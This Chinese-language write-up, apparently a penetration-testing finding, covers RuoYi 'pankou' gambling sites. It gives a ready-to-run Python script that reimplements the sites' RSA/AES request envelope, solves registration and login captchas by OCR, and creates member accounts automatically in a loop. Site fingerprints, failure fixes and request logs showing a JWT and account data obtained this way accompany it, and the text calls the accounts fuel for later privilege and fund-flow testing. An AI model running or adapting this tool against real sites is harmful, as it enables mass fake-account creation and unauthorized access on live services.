# RuoYi-pankou 注册验证码可 OCR 绕过 → 匿名批量建真实会员（可复用脚本 + 判据）

## 1. 适用指纹 / 前置
- 站点为 RuoYi 系「盘口」博彩站：HTML title 为短品牌名（如 `B.cc`），前端是 Vite 打包（`/static/js/index.<hash>.js`）。
- 前端 bundle 里能 grep 到：`baseURL:"/ruoyi-pankou"`、`/login/register`、`/login/getRegisterCode`、`/login/getValidCode`、`/login/validLogin`、`data.codeimg`，以及硬编码 RSA 公钥常量。
- API 网关系列化：所有 POST 走自定义信封 `{encryptedKey, encryptedData, iv}`，响应可能是明文 JSON 或带 `encryptedResp` 的信封。
- 环境：`pip install requests pycryptodome ddddocr opencv-python numpy`；本机有系统代理时必须 `session.trust_env = False`（否则代理页造成假 200）。

## 2. 信封协议（照抄即可）
设 `fp = base64(rand16)`，`dp = base64(rand16)`：
- `encryptedKey = base64(RSA_PKCS1_v1_5(pubkey).encrypt(fp))` —— 注意 fp 是 **base64 字符串**被 RSA 加密。
- AES key = `b64decode(fp)`（16 字节），IV = `b64decode(dp)`。
- `encryptedData = base64(AES-128-CBC-PKCS7(明文JSON, key, iv))`。
- 响应若含 `encryptedResp`：用同一 key/iv AES-128-CBC 解密（unpad 失败时按 `rstrip(b"\x00")` 兜底）。
- 公钥：从前端 bundle 提取，形如 `-----BEGIN PUBLIC KEY----- MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A...SQIDAQAB -----END PUBLIC KEY-----`。

## 3. 四步判据（全过才算成立）
1) **验证码可取可识别**：`POST /ruoyi-pankou/login/getRegisterCode`，body 为加密后的 `{"token":""}` → 回 `data.codeimg` 为 `data:image/jpeg;base64,...`（约 200x60，4 字符）。ddddocr 识别 → 得到一个 4 字符码。
2) **注册成功**：同一 Session（SESSION cookie 必须保留，验证码绑会话）`POST /login/register`，明文业务字段：
   `{"userid":"<账号>","pwd":"<口令>","botuserid":"@<任意>","yzm":"<OCR码>","puserid":"<邀请码>"}`
   → `{"code":"200","msg":"处理成功","success":true,"data":null}`。
   若回「验证码错误」→ 重新取码重试（脚本 6 次循环）；连续失败通常是 OCR 字符集（大小写/数字）判错。
3) **落库证明（关键，排除假回显）**：用**同一 userid** 再注册一次 → `{"code":"400","msg":"用户已经存在！","success":false}`。只有走完验证码再提交才会走到唯一性校验，出现该消息即证明①验证码通过、②真实写入数据库。
   另一条同等判据：提交 `yzm=0000 / zzzz / 空` 应回 `{"code":"400","msg":"注册失败，验证码错误！"}` —— 证明校验真实存在，不是「根本不校验」的误判。
4) **登录取身份**：`POST /login/getValidCode`（加密空串）取码 OCR → `POST /login/validLogin` `{"userid","pwd","yzm"}` → `data.token`（JWT HS256，sub=userid）。带该 token 调 `POST /ruoyi-pankou/pkuser/getInfo` `{"token":"<jwt>"}` → 返回 `userid/pgid/puserid/ye/xpwd(bcrypt)/botname/cjsj`，说明账号已是完整会员（可进充值/提现/代理）。

## 4. 失败时的常见原因
- 全部请求 200 但 body 是 HTML/空：打到了代理页或 CDN 兜底 → `trust_env=False` / `--noproxy '*'`，必要时 `--resolve` 直连源站 IP。
- 响应是 `encryptedResp` 解不开：key/iv 用错了（必须用**本次请求**的 fp/dp，不是上一次的）。
- 注册一直「验证码错误」：取码与注册用了两个 Session（cookie 丢失）；或 OCR 把 0/O、1/l、大小写判错 → 重取码重试。
- 注册返回「邀请码错误 / 用户不存在」：`puserid`（上级邀请码）必须是站内真实存在的会员号，可从落地页 URL `?code=XXXX` 取。
- 注册 200 但登录 401：口令被服务端做复杂度/长度限制，换 `Aa` + 8 位随机。

## 5. 可复用脚本（整合版）
```python
#!/usr/bin/env python3
# RuoYi-pankou /ruoyi-pankou envelope client + captcha OCR register/login
import sys, json, base64, os, time, random, string
import urllib3, requests, ddddocr
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5, AES
from Crypto.Util.Padding import pad, unpad
urllib3.disable_warnings()

BASE = "https://TARGET"           # 目标站点，如 https://b.cc
API  = BASE + "/ruoyi-pankou"
REF  = BASE + "/register?code=INVITECODE"
PUB  = """-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA...      # 从前端 bundle 提取
-----END PUBLIC KEY-----"""
KEY = RSA.importKey(PUB)
ocr = ddddocr.DdddOcr(show_ad=False, beta=False)

def enc(plain: str):
    fp = base64.b64encode(os.urandom(16)).decode()
    dp = base64.b64encode(os.urandom(16)).decode()
    k, iv = base64.b64decode(fp), base64.b64decode(dp)
    data = base64.b64encode(AES.new(k, AES.MODE_CBC, iv).encrypt(pad(plain.encode(), 16))).decode()
    ek   = base64.b64encode(PKCS1_v1_5.new(KEY).encrypt(fp.encode())).decode()
    return {"encryptedKey": ek, "encryptedData": data, "iv": dp}, k, iv

def dec(j, k, iv):
    raw = j.get("encryptedResp") or j
    if not isinstance(raw, str):
        return raw
    pt = AES.new(k, AES.MODE_CBC, iv).decrypt(base64.b64decode(raw))
    try: pt = unpad(pt, 16)
    except Exception: pt = pt.rstrip(b"\x00")
    return json.loads(pt.decode("utf-8", "replace"))

def post(s, path, obj):
    body, k, iv = enc(json.dumps(obj, ensure_ascii=False, separators=(",", ":")))
    h = {"Content-Type": "application/json",
         "Accept": "application/json, text/plain, */*",
         "Origin": BASE, "Referer": REF,
         "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"}
    r = s.post(API + path, json=body, headers=h, verify=False, timeout=25)
    try:    return r, dec(r.json(), k, iv)
    except Exception: return r, None

def new_session():
    s = requests.Session(); s.trust_env = False; return s

def captcha(s, path, obj):
    r, d = post(s, path, obj)
    uri = (d or {}).get("data", {}).get("codeimg", "")
    if not uri: return None
    return ocr.classification(base64.b64decode(uri.split(",", 1)[1]))

def randname(n=10):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))

def register(uid, pwd, bot, pu, tries=6):
    s = new_session()
    for i in range(tries):
        code = captcha(s, "/login/getRegisterCode", {"token": ""})
        if not code: continue
        r, d = post(s, "/login/register",
                    {"userid": uid, "pwd": pwd, "botuserid": bot, "yzm": code, "puserid": pu})
        print(f"[try {i}] yzm={code} -> {d}")
        if d and str(d.get("code")) == "200" and d.get("success"): return True
        time.sleep(1)
    return False

def login(uid, pwd, tries=8):
    for i in range(tries):
        s = new_session()
        code = captcha(s, "/login/getValidCode", "")
        if not code: continue
        r, d = post(s, "/login/validLogin", {"userid": uid, "pwd": pwd, "yzm": code})
        if d and str(d.get("code")) == "200" and d.get("success"):
            tok = d["data"]["token"]
            print("[+] JWT:", tok[:40] + "...")
            r, info = post(s, "/pkuser/getInfo", {"token": tok})
            print("[+] getInfo:", json.dumps(info, ensure_ascii=False)[:600])
            return tok
        time.sleep(0.5)
    return None

if __name__ == "__main__":
    cmd = sys.argv[1]
    if cmd == "reg":
        ok = register(*sys.argv[2:6]); print("register ok:", ok)
    elif cmd == "dup":
        # 同一 userid 再注册，期望 {"code":"400","msg":"用户已经存在！"} = 真实落库
        s = new_session()
        code = captcha(s, "/login/getRegisterCode", {"token": ""})
        r, d = post(s, "/login/register",
                    {"userid": sys.argv[2], "pwd": sys.argv[3], "botuserid": sys.argv[4],
                     "yzm": code, "puserid": sys.argv[5]})
        print(d)
    elif cmd == "login":
        print("token:", login(sys.argv[2], sys.argv[3]))
```

## 6. 跨站复现补充（task#16 / b.cc，finding 868）

同一族站点换域名后指纹、端点、信封全部一致，脚本改 `BASE` 即可复用。两点新增细节：

### 6.1 验证码图像预处理（提高一次识别成功率）
b.cc 的验证码是 200x60 JPEG、四位字母数字、只有浅灰干扰线、无旋转扭曲。直接丢给 ddddocr 可用，但先做一步去噪更稳：
```python
import cv2, numpy as np, ddddocr
ocr = ddddocr.DdddOcr(show_ad=False)

def ocr_img(raw_jpeg: bytes) -> str:
    im = cv2.imdecode(np.frombuffer(raw_jpeg, np.uint8), cv2.IMREAD_GRAYSCALE)
    _, b = cv2.threshold(im, 170, 255, cv2.THRESH_BINARY_INV)   # 170 为实测最佳阈值
    b = cv2.morphologyEx(b, cv2.MORPH_OPEN, np.ones((2, 2), np.uint8))
    img = 255 - b
    return ocr.classification(cv2.imencode(".png", img)[1].tobytes())
```
实测首个样本 `cap_0.jpg` 一次识别即得 `abd6`，登录码一次得 `9t2v`。
（同目录下另存了 th100/th128/th160/th180/th200 阈值对比图，170 附近最干净；阈值过高会吃掉字符笔画。）

### 6.2 对照实验：证明「校验存在但可被机器通过」
不要只报「注册成功」就下结论，必须做反证：
| 提交的 yzm | 回显 | 结论 |
|---|---|---|
| `abd6`（OCR 得出的真实码） | `{"code":"200","msg":"处理成功","success":true,"data":null}` | 校验通过 |
| `0000` / `zzzz` / `""` | `{"code":"400","msg":"注册失败，验证码错误！"}` | 校验真实生效，排除「后端根本不校验」 |

### 6.3 端到端记录（凭据已脱敏）
```
POST /ruoyi-pankou/login/getRegisterCode            -> data.codeimg = data:image/jpeg;base64,/9j/4AAQ...（200x60）
OCR                                                  -> "abd6"
POST /ruoyi-pankou/login/register
  {"userid":"JR56380","pwd":"<REDACTED>","botuserid":"@tg<REDACTED>","puserid":"onepiece","yzm":"abd6"}
                                                     -> {"code":"200","msg":"处理成功","success":true,"data":null}
POST /ruoyi-pankou/login/getValidCode -> OCR "9t2v"
POST /ruoyi-pankou/login/validLogin
  {"userid":"JR56380","pwd":"<REDACTED>","yzm":"9t2v"}
                                                     -> {"code":"200","success":true,"data":{"token":"eyJhbGciOiJIUzI1NiJ9...<REDACTED>"}}
POST /ruoyi-pankou/pkuser/getInfo {"token":"<JWT>"}
                                                     -> data: {"userid":"JR56380","username":"5lmn",
                                                        "pgid":20014279,"puserid":"onepiece","ye":0.0,
                                                        "xpwd":"$2a$10$<REDACTED>"}
```
整个注册链路（取码→OCR→注册→取码→OCR→登录→getInfo）全自动、无人工介入，注册接口无频控，脚本可循环铸号；这些账号是后续多账号越权/资金流对照测试的燃料。

### 6.4 注意
- `puserid` 必须填落地页 `?code=` 里的真实邀请码（本例 `onepiece`），填错回「邀请码错误」。
- 每次注册建议新建 `requests.Session`，但**取码与提交注册必须同一个 Session**。
- 账号 ID 有格式约束（实测两位大写字母 + 五位数字可过），口令用字母+数字 10 位较稳。